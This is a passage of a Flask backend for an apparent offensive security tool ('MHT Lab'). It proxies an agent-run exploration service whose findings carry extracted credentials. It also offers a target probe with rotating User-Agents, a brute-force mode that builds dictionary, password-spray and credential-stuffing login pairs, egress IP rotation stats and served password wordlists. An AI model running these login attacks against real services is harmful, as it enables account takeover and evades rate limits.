@app.route("/api/artex/tasks/<tid>", methods=["DELETE"])
def api_artex_task_delete(tid):
    q = requests.utils.quote(str(tid), safe="")
    # best-effort pause first so the agents stop before ARTEX tears the task down
    try:
        ARTEX.call("POST", "/api/tasks/%s/control" % q, {"action": "pause"}, timeout=10)
    except Exception:
        pass
    st, data = ARTEX.call("DELETE", "/api/tasks/%s" % q, None, timeout=90)
    if st not in (200, 202, 204):
        msg = (data or {}).get("error") if isinstance(data, dict) else None
        return jsonify({"ok": False, "error": msg or ("ARTEX HTTP %s" % st)}), 502
    return jsonify({"ok": True, "result": data})


@app.route("/api/artex/tasks/<tid>/activity")
def api_artex_task_activity(tid):
    """Compact live activity feed for one ARTEX task (what the agent is doing now)."""
    q = requests.utils.quote(str(tid), safe="")
    try:
        limit = max(10, min(300, int(request.args.get("limit") or 150)))
    except Exception:
        limit = 150
    st, data = ARTEX.call("GET", "/api/exploration/activity?task=%s&limit=%d" % (q, limit), timeout=12)
    if st != 200:
        msg = (data or {}).get("error") if isinstance(data, dict) else None
        return jsonify({"ok": False, "error": msg or ("ARTEX HTTP %s" % st), "items": []}), 502
    raw = (data or {}).get("items") or []
    items = []
    for a in raw:
        if not isinstance(a, dict):
            continue
        kind = str(a.get("kind") or "")
        if kind in ("usage", "tool_result"):
            continue
        summ = str(a.get("summary") or "").strip()
        tool = str(a.get("tool") or "")
        if kind == "tool_use":
            text = (tool + "  " + summ) if summ else tool
        elif kind == "result":
            text = summ or "run finished"
        elif kind == "round":
            text = summ or "round"
        elif kind == "text":
            text = summ
        else:
            text = summ or kind
        text = re.sub(r"\s+", " ", text).strip()
        if len(text) > 420:
            text = text[:417] + "…"
        items.append({
            "seq": a.get("seq") if a.get("seq") is not None else a.get("id"),
            "ts": a.get("ts") or "",
            "worker": a.get("worker") or "",
            "kind": kind,
            "tool": tool,
            "is_error": bool(a.get("is_error")),
            "text": text,
        })
    return jsonify({"ok": True, "task": str(tid), "items": items, "cursor": (data or {}).get("cursor")})


@app.route("/api/artex/findings")
def api_artex_findings():
    items, err = _artex_findings((request.args.get("task") or "").strip())
    if items is None:
        return jsonify({"ok": False, "error": err or "artex error", "findings": []}), 502
    return jsonify({"ok": True, "findings": items})


@app.route("/api/artex/findings/<fid>")
def api_artex_finding_detail(fid):
    st, data = ARTEX.call("GET", "/api/exploration/findings/" + requests.utils.quote(str(fid), safe=""), timeout=10)
    if st != 200:
        msg = (data or {}).get("error") if isinstance(data, dict) else None
        return jsonify({"ok": False, "error": msg or ("ARTEX HTTP %s" % st)}), 502
    if isinstance(data, dict):
        binds = None
        try:
            tst, tdata = ARTEX.call("GET", "/api/exploration/findings/%s/traffic" % requests.utils.quote(str(fid), safe=""), timeout=8)
            if tst == 200 and isinstance(tdata, dict):
                binds = tdata.get("bindings") or []
        except Exception:
            binds = None
        try:
            data["creds"] = _creds_for_finding(data, binds) if binds is not None else _creds_for_finding(data)
        except Exception:
            data["creds"] = _extract_creds(" ".join([data.get("summary") or "", data.get("evidence") or "", data.get("report") or ""]))
    return jsonify({"ok": True, "finding": data})


@app.route("/api/artex/findings/<fid>/traffic")
def api_artex_finding_traffic(fid):
    st, data = ARTEX.call("GET", "/api/exploration/findings/%s/traffic" % requests.utils.quote(str(fid), safe=""), timeout=10)
    if st != 200:
        msg = (data or {}).get("error") if isinstance(data, dict) else None
        return jsonify({"ok": False, "error": msg or ("ARTEX HTTP %s" % st)}), 502
    return jsonify({"ok": True, "bindings": (data or {}).get("bindings") or [], "raw": data})


@app.route("/api/artex/findings/<fid>/traffic/<bid>")
def api_artex_finding_traffic_detail(fid, bid):
    st, data = ARTEX.call("GET", "/api/exploration/findings/%s/traffic/%s" % (
        requests.utils.quote(str(fid), safe=""), requests.utils.quote(str(bid), safe="")), timeout=10)
    if st != 200:
        msg = (data or {}).get("error") if isinstance(data, dict) else None
        return jsonify({"ok": False, "error": msg or ("ARTEX HTTP %s" % st)}), 502
    return jsonify({"ok": True, "detail": data})


@app.route("/api/artex/translate", methods=["POST"])
def api_artex_translate():
    """Translate finding text (EN -> Burmese) via the configured LLM endpoint."""
    cfg = request.json or {}
    texts = cfg.get("texts") or {}
    target = (cfg.get("target") or "my").strip().lower()
    if target not in ("my", "en"):
        return jsonify({"ok": False, "error": "target must be my|en"}), 400
    if not isinstance(texts, dict) or not texts:
        return jsonify({"ok": False, "error": "texts object required"}), 400
    if len(texts) > 40:
        return jsonify({"ok": False, "error": "too many texts (max 40)"}), 400
    clean = {str(k): str(v)[:20000] for k, v in texts.items()}
    out, err = _translate_texts(clean, target)
    if out is None:
        return jsonify({"ok": False, "error": err or "translate failed"}), 502
    return jsonify({"ok": True, "target": target, "texts": out})


@app.route("/")
def index():
    return Response(PAGE, mimetype="text/html",
                    headers={"Cache-Control": "no-store, max-age=0"})


@app.route("/api/probe", methods=["POST"])
def api_probe():
    cfg = request.json or {}
    url = _target(cfg)
    t0 = time.time()
    try:
        r = requests.get(url, timeout=12, verify=False,
                         headers={"User-Agent": random.choice(UA_POOL)},
                         allow_redirects=False)
        return jsonify({
            "ok": True,
            "status": r.status_code,
            "latency": round((time.time() - t0) * 1000),
            "server": r.headers.get("Server", "-"),
            "len": len(r.content),
            "headers": dict(list(r.headers.items())[:12]),
        })
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)})


@app.route("/api/start", methods=["POST"])
def api_start():
    cfg = request.json or {}
    mode = cfg.get("mode", "http")

    if not cfg.get("url"):
        return jsonify({"ok": False, "error": "target url required"}), 400

    if mode == "brute":
        users = [u.strip() for u in (cfg.get("usernames") or "").splitlines() if u.strip()]
        pwds = [p.strip() for p in (cfg.get("passwords") or "").splitlines() if p.strip()]
        if not users or not pwds:
            return jsonify({"ok": False, "error": "need at least one username and one password"}), 400

        bf_mode = cfg.get("bf_mode", "dictionary")
        pairs = []
        if bf_mode == "spray":
            # one password across all users, repeat per password
            for p in pwds:
                for u in users:
                    pairs.append((u, p))
        elif bf_mode == "stuffing":
            # pairwise zip
            for u, p in zip(users, pwds):
                pairs.append((u, p))
        else:  # dictionary: every password for every user
            for u in users:
                for p in pwds:
                    pairs.append((u, p))

        import queue as _q
        q = _q.Queue()
        for pair in pairs:
            q.put(pair)
        cfg["_queue"] = q

    ok, msg = RUNNER.start(mode, cfg)
    if not ok:
        return jsonify({"ok": False, "error": msg}), 409
    return jsonify({"ok": True, "mode": mode})


@app.route("/api/stop", methods=["POST"])
def api_stop():
    RUNNER.stop()
    return jsonify({"ok": True})


@app.route("/api/stats")
def api_stats():
    snap = RUNNER.stats.snapshot()
    snap["active"] = RUNNER.is_active()
    snap["mode"] = RUNNER.mode
    snap["target"] = RUNNER.target

    rot = RUNNER.rotation
    if rot is not None and rot.enabled():
        snap["egress_total"] = len(rot)
        snap["egress_healthy"] = rot.healthy()
        snap["egress_state"] = rot.state()[:40]
    else:
        snap["egress_total"] = 0
        snap["egress_healthy"] = 0
        snap["egress_state"] = []
    return jsonify(snap)


@app.route("/api/wordlist", methods=["GET"])
def api_wordlist():
    name = request.args.get("name", "passwords")
    blob = WORDLISTS.get(name)
    if blob is None:
        return jsonify({"ok": False, "error": "not found"}), 404
    lines = [l.strip() for l in blob.splitlines() if l.strip()]
    return jsonify({"ok": True, "lines": lines})


# ---------------------------------------------------------------- auth routes
@app.route("/api/auth/config")
def api_auth_config():
    return jsonify({"ok": True, "enabled": FIREBASE_ENABLED, "firebase": FIREBASE_CFG,
                    "admins": ADMIN_EMAILS})


@app.route("/api/auth/me")
def api_auth_me():
    return jsonify({"ok": True, "user": dict(getattr(g, "user", {}) or {}), "firebase": FIREBASE_ENABLED})


def _admin_guard():
    u = getattr(g, "user", {}) or {}
    if u.get("role") != "admin":
        return jsonify({"ok": False, "error": "admin_only"}), 403
    return None


def _norm_email(v):
    v = (v or "").strip().lower()
    return v if re.match(r"^[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,}$", v) else ""


@app.route("/api/admin/members", methods=["GET"])
def api_admin_members():
    bad = _admin_guard()
    if bad:
        return bad
    with _members_lock:
        data = _members_load()
        members = sorted(data["members"].values(),
                         key=lambda m: (m.get("status") != "pending", -float(m.get("added_at") or 0)))
    counts = {"pending": 0, "approved": 0, "rejected": 0}
    for m in members:
        st = m.get("status") or "pending"
        counts[st] = counts.get(st, 0) + 1
    return jsonify({"ok": True, "members": members, "counts": counts, "admins": ADMIN_EMAILS})


@app.route("/api/admin/members", methods=["POST"])
def api_admin_member_add():
    bad = _admin_guard()
    if bad:
        return bad
    body = request.get_json(silent=True) or {}
    email = _norm_email(body.get("email"))
    if not email:
        return jsonify({"ok": False, "error": "invalid gmail address"}), 400
    role = "admin" if (body.get("role") == "admin" or email in ADMIN_EMAILS) else "member"
    with _members_lock:
        data = _members_load()
        m = data["members"].get(email) or {"email": email, "name": "", "added_at": time.time(), "last_login": 0}
        m["status"] = "approved"
        m["role"] = role
        if body.get("name"):
            m["name"] = str(body["name"]).strip()[:80]
        m["added_by"] = (getattr(g, "user", {}) or {}).get("email", "admin")
        data["members"][email] = m
        _members_save(data)
    return jsonify({"ok": True, "member": m})


@app.route("/api/admin/members/<email>/<action>", methods=["POST"])
def api_admin_member_action(email, action):
    bad = _admin_guard()
    if bad:
        return bad
    email = _norm_email(email)
    if not email:
        return jsonify({"ok": False, "error": "invalid email"}), 400
    with _members_lock:
        data = _members_load()
        m = data["members"].get(email)
        if not m:
            return jsonify({"ok": False, "error": "not found"}), 404
        if action in ("approve", "reject"):
            if email in ADMIN_EMAILS and action == "reject":
                return jsonify({"ok": False, "error": "admin cannot be rejected"}), 400
            m["status"] = "approved" if action == "approve" else "rejected"
            _members_save(data)
            return jsonify({"ok": True, "member": m})
        if action == "remove":
            if email in ADMIN_EMAILS:
                return jsonify({"ok": False, "error": "admin cannot be removed"}), 400
            data["members"].pop(email, None)
            _members_save(data)
            return jsonify({"ok": True, "removed": email})
    return jsonify({"ok": False, "error": "unknown action"}), 400


if __name__ == "__main__":
    PORT = int(os.environ.get("PORT", "8080"))
    print("MHT Lab -> http://127.0.0.1:%d" % PORT)
    app.run(host="127.0.0.1", port=PORT, threaded=True, debug=False)
